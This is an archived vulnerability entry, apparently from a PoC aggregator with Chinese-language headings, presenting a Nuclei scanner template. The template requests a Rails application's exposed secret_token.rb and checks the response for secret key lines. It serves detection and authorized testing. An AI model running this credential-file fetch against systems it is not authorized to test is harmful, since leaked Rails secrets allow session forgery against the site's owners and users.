---
title: 'rails-secret-token-disclosure: Ruby on Rails Secret Token Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Ruby on Rails
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/rails-secret-token-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/PGUR2S1848OdtaC5Wc5l3UaOjROngXcw62z70WpZGXvxFkv_lL9SmSlh_SIQ39iI4A3eDKxQTWjErc4DRjk3TndksVnZZ6v0aWmc0g_9
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.acunetix.com/vulnerabilities/web/ruby-on-rails-weak-known-secret-token/
- https://daniel.fone.net.nz/blog/2013/05/20/a-better-way-to-manage-the-rails-secret-token/
- https://www.exploit-db.com/exploits/27527
- https://guides.rubyonrails.org/security.html
- https://stackoverflow.com/questions/25337619/what-is-the-rails-secret-token-and-how-do-i-set-it
- https://github.com/eliotsykes/rails-security-checklist
- https://discuss.rubyonrails.org/t/rails-6-leaked-secret-token/80763
- https://hackerone.com/reports/262620
---

# rails-secret-token-disclosure: Ruby on Rails Secret Token Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PGUR2S1848OdtaC5Wc5l3UaOjROngXcw62z70WpZGXvxFkv_lL9SmSlh_SIQ39iI4A3eDKxQTWjErc4DRjk3TndksVnZZ6v0aWmc0g_9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ruby on Rails
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruby on Rails Secret Token file is exposed.

## PoC

```yaml
id: rails-secret-token-disclosure

info:
  name: Ruby on Rails Secret Token Disclosure
  author: dhiyaneshDk
  severity: medium
  description: Ruby on Rails Secret Token file is exposed.
  reference:
    - https://github.com/detectify/ugly-duckling/blob/master/modules/crowdsourced/ruby-on-rails-secret-token-disclosure.json
  metadata:
    max-request: 1
  tags: exposure,files,rails,ruby,token,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/config/initializers/secret_token.rb"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "secret_key_base ="
          - "config.secret_token ="
        part: body
        condition: and

      - type: word
        part: header
        words:
          - "text/html"
        negative: true

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008f9acaa1082fadd847c4c06d5878653b311cb3fcecc898f20522dc7ca2d2adaf022053ada9331ba806330ae85827d137814f67f9c8e3b976a7223b1b643ca50a3dfc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rails-secret-token-disclosure-ruby-on-rails-secret-token-disclosure.yaml`](../../pocs/2025/2025_rails-secret-token-disclosure-ruby-on-rails-secret-token-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/rails-secret-token-disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.acunetix.com/vulnerabilities/web/ruby-on-rails-weak-known-secret-token/
- https://daniel.fone.net.nz/blog/2013/05/20/a-better-way-to-manage-the-rails-secret-token/
- https://www.exploit-db.com/exploits/27527
- https://guides.rubyonrails.org/security.html
- https://stackoverflow.com/questions/25337619/what-is-the-rails-secret-token-and-how-do-i-set-it
- https://github.com/eliotsykes/rails-security-checklist
- https://discuss.rubyonrails.org/t/rails-6-leaked-secret-token/80763
- https://hackerone.com/reports/262620
